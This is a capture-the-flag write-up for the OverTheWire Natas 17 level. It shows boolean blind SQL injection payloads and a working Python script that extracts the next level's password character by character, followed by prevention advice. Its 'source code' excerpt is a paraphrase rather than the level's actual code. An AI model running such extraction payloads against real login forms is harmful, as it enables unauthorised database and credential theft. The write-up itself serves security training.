# Natas 17

## Objective

Recover the password for user **`natas18`** (and thus advance to level 18) when login returns only subtle true/false differences — no SQL errors, no time delay hint in basic form.

---

## Vulnerability Category

**Blind SQL Injection** — boolean-based inference

---

## Recon Process

**Browser observations**

- Login form; failed attempts show generic message.
- Source indicates password for **`natas18`** lives in the database — not in response text.

**Source code analysis**

```php
$query = "SELECT * FROM users WHERE username=\"" . $user . "\" AND password LIKE \"" . $pass . "\"";
// strcmp-style check: only ONE correct row matters
// Response differs slightly when username exists vs not
```

**Hypothesis**

Use **boolean blind SQLi**:

1. Confirm user `natas18` exists via response difference.
2. Brute-force password character-by-character with `SUBSTRING(password,N,1)` comparisons in the username field.

---

## Vulnerability Analysis

Boolean blind SQLi infers data from **two distinguishable responses** (e.g., "Welcome" vs "Wrong password", different HTML length, or presence of a keyword).

**Developer mistake:** Same concatenated SQL as earlier levels; subtle response leaks enable inference.

**OWASP mapping:** **A03:2021 – Injection**

---

## Step-by-Step Solution

### Step 1 — Confirm injection point

Test username payloads in Burp Comparer:

```
natas18" AND "1"="1
natas18" AND "1"="2
```

Look for response length or body differences.

### Step 2 — Binary search each character

```python
import requests

URL = "http://natas17.natas.labs.overthewire.org/"
AUTH = ("natas17", "YOUR_PASS")
CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

def true_response():
    r = requests.post(URL, auth=AUTH, data={
        "username": 'natas18" AND "1"="1',
        "password": ""
    })
    return len(r.text)  # or unique marker string

baseline = true_response()
password = ""

for i in range(1, 33):
    for c in CHARS:
        payload = f'natas18" AND BINARY SUBSTRING(password,{i},1)="{c}" AND "1"="1'
        r = requests.post(URL, auth=AUTH, data={"username": payload, "password": ""})
        if len(r.text) == baseline:
            password += c
            print(password)
            break
```

### Burp Intruder

- Cluster bomb or sniper on character position with grep-match on response length.

---

## Explanation

`BINARY SUBSTRING(password, i, 1) = 'c'` makes the WHERE clause succeed only when character *i* matches. The application behaves differently on matched vs unmatched queries — leaking one bit of information per request. Repeating for each position reconstructs the secret password string used for the next level's login.

```mermaid
flowchart LR
    A[Inject SUBSTRING check] --> B{Query returns row?}
    B -->|Yes| C[Response A]
    B -->|No| D[Response B]
    C --> E[Infer correct character]
```

---

## Prevention

- Parameterized queries.
- Identical responses and timing for all failed logins.
- Rate limiting and account lockout on auth endpoints.
- Monitor for high-volume repetitive login attempts (automation signature).

---

## Skills Practiced

- ✔ Boolean blind SQLi
- ✔ Response differential analysis
- ✔ Python automation
- ✔ Burp Comparer / Intruder

---

## Real World Scenario

Boolean blind SQLi powers most sqlmap `--technique=B` extractions. E-commerce sites leaking "Invalid user" vs "Wrong password" messages have enabled full credential database recovery.

**Example:** Password reset token generated from `SUBSTRING(user_password,...)` oracle in a forgotten legacy endpoint.

---

## References

- [PortSwigger — Blind SQL injection](https://portswigger.net/web-security/sql-injection/blind)
- [OWASP — SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [OverTheWire Natas](https://overthewire.org/wargames/natas/)
